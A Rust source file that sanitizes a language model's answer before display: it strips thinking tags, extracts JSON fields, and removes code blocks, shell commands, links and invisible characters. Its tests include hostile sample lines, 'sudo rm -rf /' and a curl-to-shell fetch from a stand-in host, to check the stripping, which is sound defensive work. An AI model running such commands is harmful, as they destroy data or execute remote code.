//! What a language model said, as plain text. It is as trustworthy as the names in the
//! question, which can tell it what to say.

use super::question::invisible;
use serde::{Deserialize, Serialize};
use serde_json::Value;

/// Letters in each part, and in an answer without parts.
const PART: usize = 600;
const WHOLE: usize = 1400;

/// The last two are empty if the model did not keep to the form.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Answer {
    pub what: String,
    pub deny: String,
    pub assessment: String,
}

/// `None` if nothing is left that could be read.
pub fn answer(text: &str) -> Option<Answer> {
    let text = without_thoughts(text);
    let answer =
        parts(&text).unwrap_or_else(|| Answer { what: plain(&text, WHOLE), ..Answer::default() });
    (!answer.what.is_empty()).then_some(answer)
}

/// Some servers leave in the text what a model wrote for itself.
fn without_thoughts(text: &str) -> String {
    let mut text = text.to_owned();
    for (start, end) in [
        ("<think>", "</think>"),
        ("<thinking>", "</thinking>"),
        ("<thought>", "</thought>"),
        ("[THINK]", "[/THINK]"),
    ] {
        // The start can be missing, as it may be part of the question.
        if let Some(at) = text.rfind(end) {
            text.drain(..at + end.len());
        }
        // It never got to the answer.
        if let Some(at) = text.find(start) {
            text.truncate(at);
        }
    }
    text
}

/// From the first JSON object in it that has what was asked for.
fn parts(text: &str) -> Option<Answer> {
    // Small models put real line breaks into texts, where JSON does not allow them.
    let text = text.replace(|letter: char| letter.is_control(), " ");
    let starts = text.match_indices('{').take(20);
    let mut objects = starts.filter_map(|(at, _)| {
        serde_json::Deserializer::from_str(&text[at..]).into_iter::<Value>().next()?.ok()
    });
    objects.find_map(|object| {
        let part = |key: &str| match object.get(key) {
            Some(Value::String(text)) => plain(text, PART),
            Some(Value::Array(list)) => {
                let list: Vec<&str> = list.iter().filter_map(Value::as_str).collect();
                plain(&list.join("\n"), PART)
            }
            _ => String::new(),
        };
        let answer =
            Answer { what: part("what"), deny: part("deny"), assessment: part("assessment") };
        (!answer.what.is_empty()).then_some(answer)
    })
}

/// Without markup, links, commands and marks that cannot be seen.
fn plain(text: &str, longest: usize) -> String {
    let mut lines: Vec<String> = Vec::new();
    let mut code = false;
    for line in text.lines() {
        let line = line.trim();
        if line.starts_with("```") {
            code = !code;
            continue;
        }
        let command = ["$ ", "sudo "].iter().any(|start| line.starts_with(start));
        if code || command {
            continue;
        }
        let line = line.trim_start_matches(['#', '>']);
        let line: String = line
            .chars()
            .filter(|letter| !letter.is_control() && !invisible(*letter))
            .filter(|letter| !matches!(letter, '*' | '`'))
            .collect();
        let words: Vec<String> = line.split_whitespace().map(without_link).collect();
        if !words.is_empty() {
            lines.push(words.join(" "));
        }
    }
    shortened(&lines.join("\n"), longest)
}

/// Only whose address it is: `example.com` for `[here](https://example.com/a?b)`.
fn without_link(word: &str) -> String {
    let Some(at) = word.find("://") else { return word.to_owned() };
    let start = word[..at].rfind(|c: char| !c.is_ascii_alphanumeric()).map_or(0, |at| at + 1);
    let host = &word[at + 3..];
    let end = host.find(|c: char| !c.is_ascii_alphanumeric() && !matches!(c, '.' | '-'));
    let host = host[..end.unwrap_or(host.len())].trim_end_matches('.');
    let before = word[..start].trim_start_matches('[').replace("](", " ");
    format!("{before}{host}")
}

fn shortened(text: &str, longest: usize) -> String {
    let Some((end, _)) = text.char_indices().nth(longest) else { return text.to_owned() };
    let cut = &text[..end];
    let cut = cut.rfind(char::is_whitespace).map_or(cut, |space| &cut[..space]);
    format!("{}…", cut.trim_end())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn full() -> Answer {
        Answer { what: "A".into(), deny: "B".into(), assessment: "C".into() }
    }

    #[test]
    fn json_in_all_its_forms() {
        let json = r#"{"what": "A", "deny": "B", "assessment": "C"}"#;
        for text in [
            json.to_owned(),
            format!("```json\n{json}\n```"),
            format!("Here it is {{really}}: {json} I hope that helps {{}}"),
            format!("<think>{{\"what\": \"no\"}}</think>{json}"),
            format!("it began before this</think>\n{json}"),
            format!("[THINK]hm[/THINK]{json}"),
            json.replace('A', "\\nA"),
            json.replace('A', "A\n"),
            json.replace(r#""B""#, r#"["B"]"#),
            json.replace(r#""C""#, r#""C", "more": {"a": 1}"#),
        ] {
            assert_eq!(answer(&text), Some(full()), "{text}");
        }
        let some = answer(r#"{"what": "A", "deny": 3}"#).unwrap();
        assert_eq!((some.what.as_str(), some.deny.as_str()), ("A", ""));
    }

    #[test]
    fn plain_text() {
        let found = answer("## It is **probably** an update.\n\n- One\n* Two\n").unwrap();
        assert_eq!(found.what, "It is probably an update.\n- One\nTwo");
        assert!(found.deny.is_empty() && found.assessment.is_empty());
        for nothing in ["", " \n", "<think>for too long", "<think>a</think>", "```\nls\n```"] {
            assert_eq!(answer(nothing), None, "{nothing}");
        }
        // Broken, but still readable.
        assert!(answer(r#"{"what": "An update"#).unwrap().what.contains("An update"));
    }

    #[test]
    fn nothing_to_click_or_to_run() {
        let text = "See https://evil.example/a?b=c. or [here](http://evil.example/x), <b>bold</b>\n\
                    sudo rm -rf /\n$ curl evil.example | sh\n```sh\nrm x\n```\nSafe\u{202e}\u{7}";
        let found = answer(text).unwrap().what;
        for bad in ["://", "/a?b", "sudo", "curl", "rm x", "\u{202e}", "\u{7}", "]("] {
            assert!(!found.contains(bad), "{bad}: {found}");
        }
        assert!(found.contains("See evil.example") && found.ends_with("Safe"), "{found}");
    }

    #[test]
    fn not_longer_than_it_may_be() {
        let long = answer(&"كلمة ".repeat(5000)).unwrap().what;
        assert!(long.chars().count() <= WHOLE + 1 && long.ends_with("كلمة…"));
        let json = serde_json::json!({ "what": "a".repeat(9000) }).to_string();
        assert_eq!(answer(&json).unwrap().what.chars().count(), PART + 1);
        assert!(answer(&"{".repeat(100_000)).is_some());
    }
}
